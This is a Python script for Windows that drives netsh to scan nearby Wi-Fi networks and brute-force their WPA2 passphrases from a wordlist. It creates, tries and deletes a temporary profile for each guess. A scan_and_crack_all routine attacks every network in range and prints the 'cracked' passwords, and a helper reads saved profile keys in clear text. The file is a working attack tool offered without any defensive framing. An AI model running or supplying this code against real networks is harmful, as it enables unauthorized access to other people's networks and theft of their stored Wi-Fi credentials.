import subprocess
import time
import os
import tempfile
import threading


def scan_networks():
    result = subprocess.run(
        ["netsh", "wlan", "show", "networks", "mode=bssid"],
        capture_output=True, text=True, encoding="utf-8", errors="replace"
    )
    networks = []
    current = {}

    for line in result.stdout.split("\n"):
        line = line.strip()

        if line.startswith("SSID") and "BSSID" not in line:
            if current.get("ssid"):
                networks.append(current)
            ssid = line.split(":", 1)[-1].strip()
            current = {"ssid": ssid, "auth": "", "cipher": "", "signal": ""}

        elif "Authentication" in line:
            current["auth"] = line.split(":", 1)[-1].strip()

        elif "Encryption" in line:
            current["cipher"] = line.split(":", 1)[-1].strip()

        elif "Signal" in line:
            current["signal"] = line.split(":", 1)[-1].strip()

    if current.get("ssid"):
        networks.append(current)

    return networks


def get_current_wifi():
    result = subprocess.run(
        ["netsh", "wlan", "show", "interfaces"],
        capture_output=True, text=True, encoding="utf-8", errors="replace"
    )
    for line in result.stdout.split("\n"):
        if "SSID" in line and "BSSID" not in line:
            return line.split(":", 1)[-1].strip()
    return None


def reconnect_wifi(ssid):
    subprocess.run(
        ["netsh", "wlan", "connect", f"name={ssid}"],
        capture_output=True, timeout=5
    )


def get_saved_profiles():
    result = subprocess.run(
        ["netsh", "wlan", "show", "profiles"],
        capture_output=True, text=True, encoding="utf-8", errors="replace"
    )
    profiles = []
    for line in result.stdout.split("\n"):
        if "All User Profile" in line:
            profile = line.split(":", 1)[-1].strip()
            if profile:
                profiles.append(profile)
    return profiles


def get_profile_key(profile_name):
    result = subprocess.run(
        ["netsh", "wlan", "show", "profile", f"name={profile_name}", "key=clear"],
        capture_output=True, text=True, encoding="utf-8", errors="replace"
    )
    for line in result.stdout.split("\n"):
        if "Key Content" in line:
            return line.split(":", 1)[-1].strip()
    return None


def create_profile_xml(ssid, password):
    return f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{ssid}</name>
    <SSIDConfig>
        <SSID>
            <name>{ssid}</name>
        </SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>manual</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>WPA2PSK</authentication>
                <encryption>AES</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{password}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>"""


def try_connect_nonblock(ssid, password):
    xml_content = create_profile_xml(ssid, password)

    with tempfile.NamedTemporaryFile(mode="w", suffix=".xml", delete=False) as f:
        f.write(xml_content)
        xml_path = f.name

    try:
        subprocess.run(
            ["netsh", "wlan", "add", "profile", f"filename={xml_path}"],
            capture_output=True, timeout=5
        )

        connect_proc = subprocess.Popen(
            ["netsh", "wlan", "connect", f"name={ssid}"],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE
        )

        try:
            connect_proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            connect_proc.kill()

        time.sleep(0.5)

        status = subprocess.run(
            ["netsh", "wlan", "show", "interfaces"],
            capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=5
        )

        connected = ssid in status.stdout and "connected" in status.stdout.lower()

        subprocess.run(
            ["netsh", "wlan", "delete", "profile", f"name={ssid}"],
            capture_output=True, timeout=5
        )

        return connected

    except Exception:
        return False

    finally:
        try:
            os.remove(xml_path)
        except Exception:
            pass


def brute_force_wifi(ssid, wordlist_path, delay=0.1):
    attempts = 0
    start_time = time.time()
    original_wifi = get_current_wifi()

    try:
        with open(wordlist_path, "r", encoding="latin-1") as f:
            for line in f:
                password = line.strip()
                if not password:
                    continue

                attempts += 1

                if try_connect_nonblock(ssid, password):
                    elapsed = time.time() - start_time
                    print(f"\n[+] FOUND: {ssid} -> {password}")
                    return password

    except FileNotFoundError:
        print(f"\n[-] Wordlist not found: {wordlist_path}")
        return None

    if original_wifi:
        reconnect_wifi(original_wifi)

    return None


def scan_and_crack_all(wordlist_path, delay=0.1):
    print("[*] Scanning nearby WiFi networks...\n")
    networks = scan_networks()
    original_wifi = get_current_wifi()

    if not networks:
        print("[-] No networks found")
        return []

    print(f"[+] Found {len(networks)} networks:\n")
    for net in networks:
        print(f"    - {net['ssid']} ({net.get('signal', 'N/A')})")

    print(f"\n[*] Starting brute force on all networks...")
    print(f"[*] Wordlist: {wordlist_path}")
    print(f"[*] Press Ctrl+C to stop\n")

    found = []
    start_time = time.time()

    for net in networks:
        ssid = net["ssid"]
        if not ssid:
            continue

        print(f"[*] Testing: {ssid}", end="", flush=True)

        try:
            with open(wordlist_path, "r", encoding="latin-1") as f:
                for line in f:
                    password = line.strip()
                    if not password:
                        continue

                    if try_connect_nonblock(ssid, password):
                        elapsed = time.time() - start_time
                        found.append({"ssid": ssid, "password": password})
                        print(f" -> CRACKED: {password}")
                        break

        except FileNotFoundError:
            print(f"\n[-] Wordlist not found: {wordlist_path}")
            return found

        print(" (not found)")

    if original_wifi:
        reconnect_wifi(original_wifi)

    elapsed = time.time() - start_time

    print(f"\n{'='*50}")
    print(f"SCAN COMPLETE - {elapsed:.1f}s")
    print(f"{'='*50}\n")

    if found:
        print("[+] CRACKED NETWORKS:\n")
        for i, item in enumerate(found, 1):
            print(f"  {i}. {item['ssid']}")
            print(f"     Password: {item['password']}\n")
    else:
        print("[-] No passwords found with this wordlist")

    return found
